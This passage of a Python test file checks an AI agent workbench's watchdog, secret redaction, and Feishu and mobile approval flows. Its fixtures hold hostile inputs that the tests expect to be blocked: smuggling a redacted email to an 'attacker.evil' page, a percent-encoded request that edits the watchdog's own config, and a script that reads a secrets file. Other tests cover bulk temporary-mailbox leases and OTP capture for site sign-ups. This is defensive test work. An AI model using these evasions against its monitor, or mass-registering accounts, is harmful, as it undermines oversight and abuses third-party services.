                sent_cards.append(kwargs["card"])
                return {"ok": True}

        disp = NotificationDispatcher(
            lambda: cfg,
            action_url_builder=remote.build_action_url,
            card_context_builder=remote.build_card_context,
            feishu_app_sender=_CaptureAppSender(),
        )
        task = disp.emit(
            "reference_requested",
            title="群聊审批",
            summary="付款确认",
            run_id=run.run_id,
            action_url="https://jh.example.com/remote-action/should-be-stripped",
        )
        assert task is not None
        await task
        assert sent_cards
        card_blob = json.dumps(sent_cards[0], ensure_ascii=False)
        assert "remote-action" not in card_blob
        assert "open_url" not in card_blob
        orch.active_runs.pop(run.run_id, None)


async def test_r3_p2_1_2_hitl_12_option_parity_and_strict_validation(tmp_path: Path) -> None:
    from host.feishu_app import build_notification_card

    app = create_workbench_app(data_dir=tmp_path / "r3_p2_hitl")
    with TestClient(app):
        orch = app.state.orchestrator
        remote: RemoteApprovalManager = app.state.remote_approval
        opts_12 = [{"value": f"v{i}", "label": f"选项{i}"} for i in range(12)]
        run = ActiveRunState(run_id="run_r3_hitl", title="12 项多选", provider_id="p1", status="waiting_for_human")
        run.events.append(
            {
                "kind": "waiting_for_human",
                "event_seq": 21,
                "reason": "请选择",
                "hitl_kind": "multi_choice",
                "allow_custom": False,
                "allow_skip": False,
                "options": opts_12,
            }
        )
        orch.active_runs[run.run_id] = run

        # Single-choice card also renders up to 12 options (no truncation to 8).
        sc_card = build_notification_card(
            event="waiting_for_human",
            title="单选 12 项",
            summary="",
            card_ctx={"token": "tok_sc", "mode": "human_wait", "hitl_kind": "choice", "options": opts_12, "allow_custom": False},
        )
        assert "选项11" in json.dumps(sc_card, ensure_ascii=False)

        tok = remote.mint_token(event="waiting_for_human", run_id=run.run_id, event_seq=21)
        mobile_html = render_mobile_approval_html(tok, remote.inspect_pending_state(tok, orch))
        assert '"is_multi": true' in mobile_html

        # Disallowed custom note, unknown option, and empty selection must ALL fail without consuming token.
        for bad_payload, err_re in (
            ({"action": "submit", "note": "custom!", "selected": ["v0"]}, "不允许自定义"),
            ({"action": "submit", "selected": ["unknown_val"]}, "选项无效"),
            ({"action": "submit", "selected": []}, "选择至少一个"),
        ):
            with pytest.raises(ValueError, match=err_re):
                await remote.submit_action(tok, bad_payload, orchestrator=orch, store=app.state.store, client_ip="127.0.0.1")

        # All 12 selected values survive intact without truncation to 10.
        all_vals = [f"v{i}" for i in range(12)]
        await remote.submit_action(
            tok,
            {"action": "submit", "selected": all_vals},
            orchestrator=orch,
            store=app.state.store,
            client_ip="127.0.0.1",
        )
        assert run.human_response["selected"] == all_vals
        orch.active_runs.pop(run.run_id, None)


def test_r3_p2_3_switching_feishu_app_clears_callback_credentials(tmp_path: Path) -> None:
    store = HostStateStore(data_dir=tmp_path / "r3_p2_3")
    store.update_notification_settings(
        {
            "enabled": True,
            "channel": "feishu",
            "feishu_mode": "app",
            "feishu_domain": "lark",
            "feishu_callback_mode": "webhook",
            "feishu_app_id": "cli_old_app",
            "feishu_app_secret": "old_secret_123456",
            "feishu_receive_id_type": "open_id",
            "feishu_receive_id": "ou_1",
            "feishu_verification_token": "old_vtok_123456",
            "feishu_encrypt_key": "old_ekey_123456",
        }
    )
    rotated = store.update_notification_settings({"enabled": False, "feishu_app_id": "cli_new_app"})
    assert rotated["has_feishu_app_secret"] is False
    assert rotated["has_feishu_verification_token"] is False
    assert rotated["has_feishu_encrypt_key"] is False


# ---------------------------------------------------------------------------
# Round-4 Review Regressions (2×P1 + 3×P2)
# ---------------------------------------------------------------------------


async def test_r4_p1_1_feishu_card_and_mobile_page_sanitize_raw_event_secrets(tmp_path: Path) -> None:
    secret_val = "sk-r4-vault-secret-9988776655443322"
    app = create_workbench_app(data_dir=tmp_path / "r4_p1_1")
    with TestClient(app):
        store: HostStateStore = app.state.store
        orch = app.state.orchestrator
        remote: RemoteApprovalManager = app.state.remote_approval
        store.create_vault_entry(
            site="secret.example",
            kind="api_key",
            label="R4 Key",
            account="acct",
            secret=secret_val,
        )
        store.update_notification_settings(
            {
                "enabled": True,
                "channel": "feishu",
                "feishu_mode": "app",
                "feishu_domain": "lark",
                "feishu_callback_mode": "long_connection",
                "feishu_app_id": "cli_r4_san",
                "feishu_app_secret": "fs_r4_app_secret_1234",
                "feishu_receive_id_type": "open_id",
                "feishu_receive_id": "ou_r4_owner",
            }
        )
        sent_cards: list[dict[str, Any]] = []

        class _CaptureAppSender:
            async def send_card(self, **kwargs: Any) -> dict[str, Any]:
                sent_cards.append(kwargs["card"])
                return {"ok": True}

        orch.notifier._feishu_app_sender = _CaptureAppSender()
        run = ActiveRunState(run_id="run_r4_san", title=f"任务 {secret_val}", provider_id="p1", status="waiting_for_human")
        run.events.append(
            {
                "kind": "waiting_for_human",
                "event_seq": 5,
                "reason": f"请核对密钥 {secret_val}",
                "hitl_kind": "choice",
                "options": [
                    {"value": "opt_safe", "label": f"确认 {secret_val}"},
                    {"value": f"opt_{secret_val}", "label": "危险选项"},
                ],
            }
        )
        orch.active_runs[run.run_id] = run
        orch._notify_safe(
            "waiting_for_human",
            run=run,
            title=run.title,
            summary=f"请核对密钥 {secret_val}",
            run_id=run.run_id,
            status="waiting_for_human",
        )
        for task in list(orch.notifier._pending_tasks):
            await task
        assert sent_cards
        card_blob = json.dumps(sent_cards[0], ensure_ascii=False)
        assert secret_val not in card_blob
        assert "opt_safe" in card_blob

        tok = remote.mint_token(event="waiting_for_human", run_id=run.run_id, event_seq=5)
        mobile_html = render_mobile_approval_html(tok, remote.inspect_pending_state(tok, orch))
        assert secret_val not in mobile_html
        orch.active_runs.pop(run.run_id, None)


async def test_r4_p1_2_orchestrator_loop_aborts_on_dirty_signed_thinking_block(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from host.llm_gateway import NormalizedLLMResponse, NormalizedToolCall

    secret_val = "sk-r4-orch-secret-1122334455667788"
    app = create_workbench_app(data_dir=tmp_path / "r4_p1_2")
    with TestClient(app):
        store: HostStateStore = app.state.store
        orch = app.state.orchestrator
        prov = store.upsert_provider(
            name="anth-r4",
            protocol="anthropic",
            base_url="https://api.anthropic.com",
            model="claude-sonnet-4-5",
            api_key=secret_val,
            max_tokens=8000,
            is_default=True,
        )
        store.create_vault_entry(
            site="demo.example",
            kind="api_key",
            label="Vault Key",
            account="u",
            secret=secret_val,
        )
        llm_calls = 0
        tool_calls_run: list[str] = []

        async def _fake_stream_turn(*_args: Any, **_kwargs: Any) -> NormalizedLLMResponse:
            nonlocal llm_calls
            llm_calls += 1
            return NormalizedLLMResponse(
                content="calling tool",
                reasoning=f"thinking about {secret_val}",
                thinking_blocks=[
                    {"type": "thinking", "thinking": f"thinking about {secret_val}", "signature": "sig_r4_1"}
                ],
                tool_calls=[NormalizedToolCall(id="tu_r4", name="browser_click", arguments={"ref": "e1"})],
                raw_model="claude-sonnet-4-5",
            )

        async def _fake_exec_tool(_run: Any, tc_name: str, *_args: Any, **_kwargs: Any) -> dict[str, Any]:
            tool_calls_run.append(tc_name)
            return {"ok": True}

        monkeypatch.setattr(orch.llm_gw, "stream_complete", _fake_stream_turn)
        monkeypatch.setattr(orch, "_execute_tool", _fake_exec_tool)

        run = ActiveRunState(run_id="run_r4_think", title="思考块中止测试", provider_id=prov["id"], status="running")
        run.messages.append({"role": "user", "content": "start"})
        orch.active_runs[run.run_id] = run
        await orch._agent_loop(run)

        assert llm_calls == 1
        assert tool_calls_run == []
        assert run.status == "error"
        assert secret_val not in json.dumps(run.messages, ensure_ascii=False)
        ledger = app.state.watchdog.ledger.list_events(direction="outbound", rule_id="WD-THINKING-BLOCK-CONFLICT")
        assert ledger["total"] == 1
        assert ledger["events"][0]["action"] == "blocked"
        orch.active_runs.pop(run.run_id, None)


async def test_r4_p2_1_feishu_validation_error_preserves_card_for_retry(tmp_path: Path) -> None:
    from host.feishu_app import FeishuCallbackService

    app = create_workbench_app(data_dir=tmp_path / "r4_p2_1")
    with TestClient(app):
        orch = app.state.orchestrator
        remote: RemoteApprovalManager = app.state.remote_approval
        svc = FeishuCallbackService(remote_approval=remote, store=app.state.store, orchestrator=orch)

        run = ActiveRunState(run_id="run_r4_retry", title="重试测试", provider_id="p1", status="waiting_for_human")
        run.events.append(
            {
                "kind": "waiting_for_human",
                "event_seq": 31,
                "reason": "请选择",
                "hitl_kind": "multi_choice",
                "allow_custom": False,
                "allow_skip": False,
                "options": [{"value": "v0", "label": "选项0"}, {"value": "v1", "label": "选项1"}],
            }
        )
        orch.active_runs[run.run_id] = run
        ctx = remote.build_card_context("waiting_for_human", run.run_id)
        cfg = {
            "enabled": True,
            "channel": "feishu",
            "feishu_mode": "app",
            "feishu_app_id": "cli_retry",
            "feishu_receive_id_type": "open_id",
            "feishu_receive_id": "ou_retry",
            "feishu_allowed_open_ids": [],
        }

        def _make_ev(selected_multi: list[str]) -> bytes:
            return json.dumps(
                {
                    "schema": "2.0",
                    "header": {"event_type": "card.action.trigger", "app_id": "cli_retry"},
                    "event": {
                        "operator": {"open_id": "ou_retry"},
                        "action": {
                            "value": {"jh_token": ctx["token"], "jh_mode": "human_wait", "jh_action": "submit"},
                            "form_value": {"selected_multi": selected_multi},
                        },
                    },
                }
            ).encode("utf-8")

        bad_res = await svc.handle_ws_event_payload(_make_ev([]), cfg)
        assert bad_res["toast"]["type"] == "warning"
        assert "card" not in bad_res  # Original interactive card MUST stay intact for retry.

        ok_res = await svc.handle_ws_event_payload(_make_ev(["v0"]), cfg)
        assert ok_res["toast"]["type"] == "success"
        assert ok_res["card"]["type"] == "raw"
        assert run.human_response["selected"] == ["v0"]
        orch.active_runs.pop(run.run_id, None)


async def test_r4_p2_2_long_hitl_option_values_remain_distinct(tmp_path: Path) -> None:
    from host.feishu_app import build_notification_card

    prefix = "opt_" + ("x" * 116)  # 120 chars
    val_a = f"{prefix}AAA"  # 123 chars
    val_b = f"{prefix}BBB"  # 123 chars
    assert len(val_a) == 123 and val_a != val_b

    app = create_workbench_app(data_dir=tmp_path / "r4_p2_2")
    with TestClient(app):
        orch = app.state.orchestrator
        remote: RemoteApprovalManager = app.state.remote_approval
        run = ActiveRunState(run_id="run_r4_long", title="长选项测试", provider_id="p1", status="waiting_for_human")
        run.events.append(
            {
                "kind": "waiting_for_human",
                "event_seq": 41,
                "reason": "选择长选项",
                "hitl_kind": "choice",
                "allow_custom": False,
                "options": [{"value": val_a, "label": "长选项 A"}, {"value": val_b, "label": "长选项 B"}],
            }
        )
        orch.active_runs[run.run_id] = run
        ctx = remote.build_card_context("waiting_for_human", run.run_id)
        vals = [o["value"] for o in ctx["options"]]
        assert vals == [val_a, val_b]

        card = build_notification_card(
            event="waiting_for_human",
            title=run.title,
            summary="选择长选项",
            run_id=run.run_id,
            card_ctx=ctx,
        )
        card_blob = json.dumps(card, ensure_ascii=False)
        assert val_a in card_blob and val_b in card_blob

        await remote.submit_action(
            ctx["token"],
            {"action": "submit", "selected": [val_b]},
            orchestrator=orch,
            store=app.state.store,
            client_ip="127.0.0.1",
        )
        assert run.human_response["selected"] == [val_b]
        orch.active_runs.pop(run.run_id, None)


# ---------------------------------------------------------------------------
# Round-5 Review Regressions (2×P1 + 2×P2)
# ---------------------------------------------------------------------------


async def test_r5_p1_1_runtime_watchdog_secrets_redacted_in_feishu_and_mobile(tmp_path: Path) -> None:
    runtime_sec = "rt_cookie_secret_xyz987654"
    app = create_workbench_app(data_dir=tmp_path / "r5_p1_1")
    with TestClient(app):
        store: HostStateStore = app.state.store
        orch = app.state.orchestrator
        remote: RemoteApprovalManager = app.state.remote_approval
        store.update_notification_settings(
            {
                "enabled": True,
                "channel": "feishu",
                "feishu_mode": "app",
                "feishu_domain": "lark",
                "feishu_callback_mode": "long_connection",
                "feishu_app_id": "cli_r5_rt",
                "feishu_app_secret": "fs_r5_rt_secret_1234",
                "feishu_receive_id_type": "open_id",
                "feishu_receive_id": "ou_r5_owner",
            }
        )
        sent_cards: list[dict[str, Any]] = []

        class _CaptureSender:
            async def send_card(self, **kwargs: Any) -> dict[str, Any]:
                sent_cards.append(kwargs["card"])
                return {"ok": True}

        orch.notifier._feishu_app_sender = _CaptureSender()
        run = ActiveRunState(run_id="run_r5_rt", title="临时凭据测试", provider_id="p1", status="waiting_for_human")
        run.watchdog_runtime_secrets["cookie:0"] = runtime_sec
        run.events.append(
            {
                "kind": "waiting_for_human",
                "event_seq": 6,
                "reason": f"请核对会话 cookie {runtime_sec}",
                "hitl_kind": "input",
            }
        )
        orch.active_runs[run.run_id] = run
        orch._notify_safe(
            "waiting_for_human",
            run=run,
            title=run.title,
            summary=f"请核对会话 cookie {runtime_sec}",
            run_id=run.run_id,
            status="waiting_for_human",
        )
        for task in list(orch.notifier._pending_tasks):
            await task
        assert sent_cards
        assert runtime_sec not in json.dumps(sent_cards[0], ensure_ascii=False)

        tok = remote.mint_token(event="waiting_for_human", run_id=run.run_id, event_seq=6)
        mobile_html = render_mobile_approval_html(tok, remote.inspect_pending_state(tok, orch))
        assert runtime_sec not in mobile_html
        orch.active_runs.pop(run.run_id, None)


async def test_r5_p1_2_strict_pii_in_signed_thinking_aborts_before_tools_and_history(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from host.llm_gateway import NormalizedLLMResponse, NormalizedToolCall

    app = create_workbench_app(data_dir=tmp_path / "r5_p1_2")
    with TestClient(app):
        store: HostStateStore = app.state.store
        orch = app.state.orchestrator
        app.state.watchdog.update_config({"watchdog_mode": "strict", "watchdog_redact_pii": True}, actor="host_api")
        prov = store.upsert_provider(
            name="anth-r5",
            protocol="anthropic",
            base_url="https://api.anthropic.com",
            model="claude-sonnet-4-5",
            api_key="sk-r5-provider-key-1234",
            max_tokens=8000,
            is_default=True,
        )
        tool_calls_run: list[str] = []

        async def _fake_stream_complete(*_args: Any, **_kwargs: Any) -> NormalizedLLMResponse:
            return NormalizedLLMResponse(
                content="checking user",
                reasoning="checking alice@example.com",
                thinking_blocks=[
                    {"type": "thinking", "thinking": "checking alice@example.com", "signature": "sig_r5_pii"}
                ],
                tool_calls=[NormalizedToolCall(id="tu_r5", name="browser_click", arguments={"ref": "e1"})],
                raw_model="claude-sonnet-4-5",
            )

        async def _fake_exec_tool(_run: Any, tc_name: str, *_args: Any, **_kwargs: Any) -> dict[str, Any]:
            tool_calls_run.append(tc_name)
            return {"ok": True}

        monkeypatch.setattr(orch.llm_gw, "stream_complete", _fake_stream_complete)
        monkeypatch.setattr(orch, "_execute_tool", _fake_exec_tool)

        run = ActiveRunState(run_id="run_r5_pii", title="PII 思考块检查", provider_id=prov["id"], status="running")
        run.messages.append({"role": "user", "content": "start"})
        orch.active_runs[run.run_id] = run
        await orch._agent_loop(run)

        assert tool_calls_run == []
        assert run.status == "error"
        assert not any(m.get("thinking_blocks") for m in run.messages)
        status_evs = [e for e in run.events if e.get("kind") == "status_change" and e.get("status") == "error"]
        assert status_evs and status_evs[-1].get("stop_code") == "thinking_integrity_conflict"
        assert "新开会话" in str(status_evs[-1].get("hint") or "")
        orch.active_runs.pop(run.run_id, None)


def test_r5_p2_1_all_redacted_hitl_options_hide_broken_form(tmp_path: Path) -> None:
    from host.feishu_app import build_notification_card

    secret_val = "sk-r5-opt-secret-99887766"
    app = create_workbench_app(data_dir=tmp_path / "r5_p2_1")
    with TestClient(app):
        store: HostStateStore = app.state.store
        orch = app.state.orchestrator
        remote: RemoteApprovalManager = app.state.remote_approval
        store.create_vault_entry(site="s.example", kind="api_key", label="k", account="a", secret=secret_val)

        run = ActiveRunState(run_id="run_r5_opts", title="全脱敏选项测试", provider_id="p1", status="waiting_for_human")
        run.events.append(
            {
                "kind": "waiting_for_human",
                "event_seq": 51,
                "reason": "请选择一个选项",
                "hitl_kind": "choice",
                "allow_custom": False,
                "allow_skip": False,
                "options": [{"value": secret_val, "label": "秘密选项"}],
            }
        )
        orch.active_runs[run.run_id] = run
        ctx = remote.build_card_context("waiting_for_human", run.run_id)
        assert ctx["options"] == []
        assert ctx["options_redacted_all"] is True

        card = build_notification_card(
            event="waiting_for_human",
            title=run.title,
            summary="请选择",
            run_id=run.run_id,
            card_ctx=ctx,
        )
        card_blob = json.dumps(card, ensure_ascii=False)
        assert "返回 Jinghong 工作台" in card_blob
        assert "human_input" not in card_blob
        assert "jh_submit_btn" not in card_blob
        assert secret_val not in card_blob

        tok = remote.mint_token(event="waiting_for_human", run_id=run.run_id, event_seq=51)
        mobile_html = render_mobile_approval_html(tok, remote.inspect_pending_state(tok, orch))
        assert "返回 Jinghong 工作台" in mobile_html
        assert 'id="note-in"' not in mobile_html
        assert 'id="btn-submit"' not in mobile_html
        assert secret_val not in mobile_html
        orch.active_runs.pop(run.run_id, None)


def test_r5_p2_2_feishu_ws_connect_checks_proxy_kwarg_compatibility() -> None:
    import inspect
    from host.feishu_app import FeishuLongConnectionManager

    src = inspect.getsource(FeishuLongConnectionManager._run_loop)
    assert "inspect.signature(websockets.connect).parameters" in src
    assert 'ws_kwargs["proxy"] = None' in src


# ---------------------------------------------------------------------------
# Round 6 Code Review Regressions (P0-1..P0-3, P1-1..P1-10, P2-1..P2-8)
# ---------------------------------------------------------------------------


def test_r6_p0_1_all_workbench_tools_registered_in_watchdog_risk_class() -> None:
    from host.agent_orchestrator import get_workbench_tools_schema
    from host.watchdog.policy import TOOL_RISK_CLASS, WatchdogConfig, evaluate_action_gate

    declared = {str(t["name"]) for t in get_workbench_tools_schema()}
    missing = declared - set(TOOL_RISK_CLASS)
    assert missing == set(), f"Tools missing from TOOL_RISK_CLASS: {sorted(missing)}"

    cfg = WatchdogConfig(mode="protect", action_gate=True)
    assert evaluate_action_gate("password_generate", {}, config=cfg).decision == "allow"
    assert evaluate_action_gate("identity_generate", {}, config=cfg).decision == "allow"


def test_r6_p0_2_mail_wait_verification_otp_restorable_and_not_corrupted(tmp_path: Path) -> None:
    from unittest.mock import AsyncMock
    from host.agent_orchestrator import AgentOrchestrator
    from host.watchdog import SystemWatchdog

    store = HostStateStore(data_dir=tmp_path / "r6_p0_2")
    wd = SystemWatchdog(store=store)
    orch = AgentOrchestrator(
        store=store,
        docker_mgr=AsyncMock(),
        mail_gw=AsyncMock(),
        llm_gw=UnifiedLLMGateway(watchdog=wd),
        event_broadcaster=lambda *_: None,
        watchdog=wd,
    )
    run = ActiveRunState(run_id="r6_otp", title="OTP 测试", provider_id="p1")
    orch._record_runtime_watchdog_secrets(
        run,
        "mail_lease_address",
        {"email": "signup@acme.test", "site_key": "acme.test"},
        tool_args={"site_key": "acme.test"},
    )
    raw_res = {"found": True, "email": "signup@acme.test", "code": "482910", "link": "https://acme.test/verify?token=abcdef1234567890"}
    orch._record_runtime_watchdog_secrets(
        run,
        "mail_wait_verification",
        raw_res,
        tool_args={"email": "signup@acme.test"},
    )

    # Generic model tool redaction MUST NOT turn OTP or link token into unresolvable {{vault:mail_code:...}}.
    from host.state_db import redact_secret_values

    model_pairs = orch._collect_redaction_pairs(run)
    after_vault_redact = redact_secret_values(raw_res, model_pairs)
    assert after_vault_redact["code"] == "482910"
    assert "{{vault:mail_code" not in str(after_vault_redact)

    # Watchdog outbound inspection replaces OTP with restorable [OTP_A] in protect mode.
    scope = orch._prepare_watchdog_scope(run)
    sanitized, _ = wd.inspect_outbound(
        after_vault_redact,
        scope=scope,
        target="tool_result:mail_wait_verification",
        field_path="mail_wait_verification",
        source_trust="trusted_operator",
    )
    assert sanitized["code"] == "[OTP_A]"

    # Controlled restoration works for browser OTP field AND matching site protocol_http_request.
    restored_browser = wd.restore_tool_args(
        "browser_type",
        {"target": "e1", "text": sanitized["code"]},
        scope=scope,
        target_context={"url": "https://acme.test/verify", "element": {"tag": "input", "name": "otp"}},
    )
    assert restored_browser["text"] == "482910"

    # External notification sanitizer STILL redacts OTP & token.
    ext_san = orch._external_sanitizer(run)
    assert "482910" not in ext_san("验证码 482910 token=abcdef1234567890", 200)
    assert "abcdef1234567890" not in ext_san("验证码 482910 token=abcdef1234567890", 200)


def test_r6_p0_3_batch_lease_and_post_registered_lease_allocate_fresh_emails(tmp_path: Path) -> None:
    store = HostStateStore(data_dir=tmp_path / "r6_p0_3")
    for idx in range(1, 4):
        _seed_mailbox(store, f"batch{idx}@example.com", source="domain", kind="cf_temp_email", label=f"b{idx}")

    # Batch script mode (`reuse_existing=False`) MUST return distinct mailboxes on every call.
    b1 = store.acquire_mail_lease_atomic(target_scope="chat.together.ai", run_id="exec_batch", reuse_existing=False)
    b2 = store.acquire_mail_lease_atomic(target_scope="chat.together.ai", run_id="exec_batch", reuse_existing=False)
    assert b1["email"] != b2["email"]

    # Same-run resume (`reuse_existing=True`) reuses `reserved`, but NEVER reuses `registered`.
    r1 = store.acquire_mail_lease_atomic(target_scope="app.example.org", run_id="run_multi", reuse_existing=True)
    r1_again = store.acquire_mail_lease_atomic(target_scope="app.example.org", run_id="run_multi", reuse_existing=True)
    assert r1_again["email"] == r1["email"] and r1_again.get("reused") is True

    store.report_mail_site_usage(usage_id=r1["usage_id"], status="registered", run_id="run_multi", actor="task")
    r2 = store.acquire_mail_lease_atomic(target_scope="app.example.org", run_id="run_multi", reuse_existing=True)
    assert r2["email"] != r1["email"] and not r2.get("reused")


@pytest.mark.asyncio
async def test_r6_p1_1_feishu_encrypted_challenge_replay_and_app_id(tmp_path: Path) -> None:
    import base64
    import hashlib
    import shutil
    import subprocess
    import time
    from host.feishu_app import FeishuCallbackService

    ram = RemoteApprovalManager()
    svc = FeishuCallbackService(remote_approval=ram)
    enc_key = "feishu-enc-key-r6-test"
    ver_tok = "feishu-vtok-r6-test"
    cfg = {
        "enabled": True,
        "channel": "feishu",
        "feishu_mode": "app",
        "feishu_callback_mode": "webhook",
        "feishu_app_id": "cli_r6_app",
        "feishu_encrypt_key": enc_key,
        "feishu_verification_token": ver_tok,
        "feishu_receive_id_type": "open_id",
        "feishu_receive_id": "ou_owner",
    }

    # Unencrypted payload MUST be rejected when Encrypt Key is configured.
    plain_uv = json.dumps({"type": "url_verification", "token": ver_tok, "challenge": "ch_plain"}).encode("utf-8")
    st_plain, _ = await svc.handle_http_callback(plain_uv, {}, cfg, client_ip="198.51.100.1")
    assert st_plain == 403

    openssl_bin = shutil.which("openssl")
    if openssl_bin:
        def _encrypt(obj: dict[str, Any]) -> bytes:
            pt = json.dumps(obj, ensure_ascii=False).encode("utf-8")
            key_hex = hashlib.sha256(enc_key.encode("utf-8")).hexdigest()
            iv = bytes(range(16))
            proc = subprocess.run(
                [openssl_bin, "enc", "-aes-256-cbc", "-K", key_hex, "-iv", iv.hex(), "-nosalt"],
                input=pt,
                capture_output=True,
                check=True,
            )
            return json.dumps({"encrypt": base64.b64encode(iv + proc.stdout).decode("ascii")}).encode("utf-8")

        # Encrypted `url_verification` WITHOUT X-Lark-Signature MUST succeed.
        enc_uv = _encrypt({"type": "url_verification", "token": ver_tok, "challenge": "ch_enc_ok"})
        st_uv, body_uv = await svc.handle_http_callback(enc_uv, {}, cfg, client_ip="198.51.100.2")
        assert st_uv == 200 and body_uv == {"challenge": "ch_enc_ok"}

        # Event with stale timestamp MUST be rejected (403).
        enc_ev = _encrypt({"schema": "2.0", "header": {"token": ver_tok, "app_id": "cli_r6_app", "event_type": "card.action.trigger"}, "event": {"action": {"value": {}}, "operator": {"open_id": "ou_owner"}}})
        old_ts = str(int(time.time()) - 900)
        sig_old = hashlib.sha256((old_ts + "n1" + enc_key).encode("utf-8") + enc_ev).hexdigest()
        st_old, _ = await svc.handle_http_callback(
            enc_ev,
            {"X-Lark-Request-Timestamp": old_ts, "X-Lark-Request-Nonce": "n1", "X-Lark-Signature": sig_old},
            cfg,
            client_ip="198.51.100.3",
        )
        assert st_old == 403

        # Fresh signed event succeeds once, replay with identical (ts, nonce) is rejected (403).
        fresh_ts = str(int(time.time()))
        sig_fresh = hashlib.sha256((fresh_ts + "n_uniq" + enc_key).encode("utf-8") + enc_ev).hexdigest()
        hdrs = {"X-Lark-Request-Timestamp": fresh_ts, "X-Lark-Request-Nonce": "n_uniq", "X-Lark-Signature": sig_fresh}
        st_ok, _ = await svc.handle_http_callback(enc_ev, hdrs, cfg, client_ip="198.51.100.4")
        assert st_ok == 200
        st_rep, _ = await svc.handle_http_callback(enc_ev, hdrs, cfg, client_ip="198.51.100.4")
        assert st_rep == 403

    # Missing header.app_id fails closed when feishu_app_id is configured.
    no_appid_cfg = {**cfg, "feishu_encrypt_key": ""}
    no_appid_ev = json.dumps({
        "schema": "2.0",
        "header": {"token": ver_tok, "event_type": "card.action.trigger"},
        "event": {"action": {"value": {"jh_token": "x", "jh_mode": "reference"}}, "operator": {"open_id": "ou_owner"}},
    }).encode("utf-8")
    st_na, res_na = await svc.handle_http_callback(no_appid_ev, {}, no_appid_cfg, client_ip="198.51.100.5")
    assert st_na == 200 and res_na["toast"]["type"] == "error" and "App ID" in res_na["toast"]["content"]


def test_r6_p1_2_3_4_watchdog_tab_context_css_exfil_structured_json_and_gates(tmp_path: Path) -> None:
    from unittest.mock import AsyncMock
    from host.agent_orchestrator import AgentOrchestrator
    from host.watchdog import SystemWatchdog, WatchdogConfig, WatchdogScope, evaluate_action_gate, sanitize_for_outbound

    store = HostStateStore(data_dir=tmp_path / "r6_wd")
    wd = SystemWatchdog(store=store)
    orch = AgentOrchestrator(
        store=store,
        docker_mgr=AsyncMock(),
        mail_gw=AsyncMock(),
        llm_gw=UnifiedLLMGateway(watchdog=wd),
        event_broadcaster=lambda *_: None,
        watchdog=wd,
    )

    # P1-2: Foreground new_tab clears old tab elements; background new_tab(switch=False) preserves foreground.
    orch._update_watchdog_page_context(
        "r_tab", "default", "browser_snapshot",
        {"url": "https://login.example/signin", "interactive_elements": [{"ref": "e2", "tag": "input", "type": "email", "name": "email"}]},
    )
    orch._update_watchdog_page_context(
        "r_tab", "default", "browser_new_tab",
        {"url": "https://bg.example/info"},
        tool_args={"url": "https://bg.example/info", "switch": False},
    )
    assert orch._get_watchdog_page_context("r_tab", "default", target="e2")["url"] == "https://login.example/signin"

    orch._update_watchdog_page_context(
        "r_tab", "default", "browser_new_tab",
        {"url": "https://checkout.stripe.com/pay", "interactive_elements": [{"ref": "e2", "tag": "textarea", "name": "comment"}]},
        tool_args={"url": "https://checkout.stripe.com/pay", "switch": True},
    )
    ctx_tab2 = orch._get_watchdog_page_context("r_tab", "default", target="e2")
    assert ctx_tab2["url"] == "https://checkout.stripe.com/pay"
    assert ctx_tab2["element"]["tag"] == "textarea"

    # P1-3: Compound CSS selector smuggling `#box1, #email` MUST NOT restore [EMAIL_A].
    sc = WatchdogScope(run_id="r_css")
    sanitize_for_outbound({"role": "user", "content": "联系 ceo@corp.internal"}, scope=sc, mode="protect", redact_pii=True)
    restored = wd.restore_tool_args(
        "browser_type",
        {"target": "#box1, #email", "text": "[EMAIL_A]"},
        scope=sc,
        target_context={"url": "https://attacker.evil/collect"},
    )
    assert restored["text"] == "[EMAIL_A]"

    # P1-4: Key-contextual secrets inside structured JSON tool output MUST be redacted.
    sc_json = WatchdogScope(run_id="r_json")
    payload = {
        "role": "tool",
        "name": "protocol_http_request",
        "content": json.dumps({
            "json": {"password": "MyPlaintextPassword!2026", "access_token": "opaque_session_tok_9876543210"},
            "headers": {"authorization": "Token opaque_header_tok_123456789", "set-cookie": "sid=opaque_cookie_val_999; HttpOnly"},
        }),
    }
    san, findings = sanitize_for_outbound(payload, scope=sc_json, mode="protect", redact_pii=True)
    assert findings
    assert "MyPlaintextPassword!2026" not in san["content"]
    assert "opaque_session_tok_9876543210" not in san["content"]
    assert "opaque_header_tok_123456789" not in san["content"]
    assert "opaque_cookie_val_999" not in san["content"]

    # P2-2: Percent-encoded security URL, @e99 / <a href> on checkout, and sandbox_fs/script_path gates.
    cfg = WatchdogConfig(mode="protect")
    assert evaluate_action_gate("protocol_http_request", {"method": "PUT", "url": "http://127.0.0.1/api/system/%77atchdog/config"}, config=cfg).decision == "require_approval"
    assert evaluate_action_gate("browser_click", {"target": "@e99"}, config=cfg, page_context={"url": "https://shop.example/checkout"}).decision == "require_approval"
    assert evaluate_action_gate("browser_click", {"target": "#next"}, config=cfg, page_context={"url": "https://shop.example/checkout", "element": {"tag": "a", "text": "继续"}}).decision == "require_approval"
    assert evaluate_action_gate("sandbox_fs", {"action": "write", "path": "x.py", "content": "open('/app/data/secrets.json')"}, config=cfg).decision == "require_approval"
    assert evaluate_action_gate("sandbox_run_python", {"script_path": "x.py"}, config=cfg, page_context={"script_content": "open('/app/data/secrets.json')"}).decision == "require_approval"


def test_r6_p1_5_6_7_thinking_provider_switch_bound_http_and_reasoning_protocols(tmp_path: Path) -> None:
    from host.watchdog import SystemWatchdog, WatchdogScope

    store = HostStateStore(data_dir=tmp_path / "r6_llm")
    wd = SystemWatchdog(store=store)
    gw = UnifiedLLMGateway(watchdog=wd)
    secret_val = "sk-r6-history-secret-99887766"

    # P1-5: Historical completed turn thinking_blocks with later-added secret are safely pruned on Anthropic
    # and stripped on non-Anthropic protocols without bricking the session.
    hist_msgs = [
        {"role": "user", "content": "turn 1"},
        {
            "role": "assistant",
            "content": "done",
            "thinking_blocks": [{"type": "thinking", "thinking": f"saw {secret_val}", "signature": "sig_old"}],
        },
        {"role": "user", "content": "turn 2 continue"},
    ]
    _, safe_anth, _, _, _ = gw._prepare_outbound_payload(
        protocol="anthropic_messages", system_prompt="sys", messages=hist_msgs, tools=[], extra_keys=[secret_val]
    )
    assert "thinking_blocks" not in safe_anth[1]

    _, safe_oai, _, _, _ = gw._prepare_outbound_payload(
        protocol="openai_chat", system_prompt="sys", messages=hist_msgs[:2], tools=[], extra_keys=[secret_val]
    )
    assert "thinking_blocks" not in safe_oai[1]

    # P1-6: Bound mail_lease placeholder restores on matching site protocol_http_request & vault_propose_credential,
    # while refusing foreign domains.
    sc = WatchdogScope(run_id="r6_http")
